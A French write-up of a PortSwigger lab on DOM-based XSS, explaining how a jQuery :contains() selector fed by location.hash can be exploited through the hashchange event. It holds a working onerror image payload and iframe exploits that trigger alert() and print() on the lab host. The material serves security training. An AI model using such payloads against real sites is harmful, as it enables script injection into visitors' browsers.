---
icon: code
---

# XSS DOM avec jQuery et événement hashchange

### DOM XSS in jQuery selector sink using a hashchange event

{% embed url="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event" %}

Ce laboratoire contient une vulnérabilité XSS côté client sur la page d'accueil. Le code utilise la fonction sélecteur `$()` de jQuery pour cibler automatiquement un article dont le titre est passé via `location.hash`. L'objectif du lab est d'obtenir un exploit qui, lorsqu'un visiteur l'ouvre, appelle `print()` dans son navigateur.

{% code overflow="wrap" %}
```javascript
$(window).on('hashchange', function(){
   var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
   if (post) post.get(0).scrollIntoView();
});
```
{% endcode %}

* La fonction récupère le fragment d'URL (`window.location.hash`), en retire le `#` avec `slice(1)` et le décode avec `decodeURIComponent`.
* Ce texte est ensuite concaténé directement dans un sélecteur jQuery `:contains(...)`. Comme il n'y a pas d'échappement, un contenu spécialement construit peut casser la syntaxe et injecter du HTML/JS via des vecteurs comme des attributs `onerror`.
* Le code déclenche l'action uniquement quand le hash change (`hashchange`), donc un simple lien initial sans hash ne déclenchera rien tant que le fragment ne sera pas modifié côté client.

<figure><img src="../../.gitbook/assets/{75B58B79-B8E8-4E61-9F0F-2BA78CC97674}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{9FABD413-D13E-4D1F-AE12-C52F44582129}.png" alt=""><figcaption></figcaption></figure>

* On profite du fait que la modification du `#` déclenche l'événement. L'exploit doit donc forcer le navigateur de la victime à charger une URL avec un fragment contenant le payload.
* Une méthode courante consiste à utiliser un `<iframe>` référençant la page cible, puis, lors du `onload`, à modifier dynamiquement son `src` pour y ajouter le fragment malveillant (ce qui provoquera le `hashchange` et l'exécution du sélecteur vulnérable).
* Le payload injecté doit provoquer l'exécution de `print()` dans le contexte de la victime.

Injection basique pour provoquer une erreur d'image (test) :

```javascript
#<img src="test" onerror=alert(0)>
```

<figure><img src="../../.gitbook/assets/{D8906418-2217-4140-BAA6-88590C5C9646}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{DF13872F-5551-449B-BD26-9FC153B38BE5}.png" alt=""><figcaption></figcaption></figure>

* Exploit via iframe — première version (alerte) :

{% code overflow="wrap" %}
```javascript
<iframe src="https://0ae1001d04e8f3e6821eeced00310035.web-security-academy.net/#" onload="this.src += '<img src=0 onerror=alert(0)>'"></iframe>
```
{% endcode %}

* Exploit final visant `print()` (version adaptée) :

{% code overflow="wrap" %}
```javascript
<iframe src="https://0ae1001d04e8f3e6821eeced00310035.web-security-academy.net/#" onload="this.src += '<img src=0 onerror=print()>'"></iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{1098B7F6-49F7-4AB7-9300-F0E5029C0F16}.png" alt=""><figcaption></figcaption></figure>
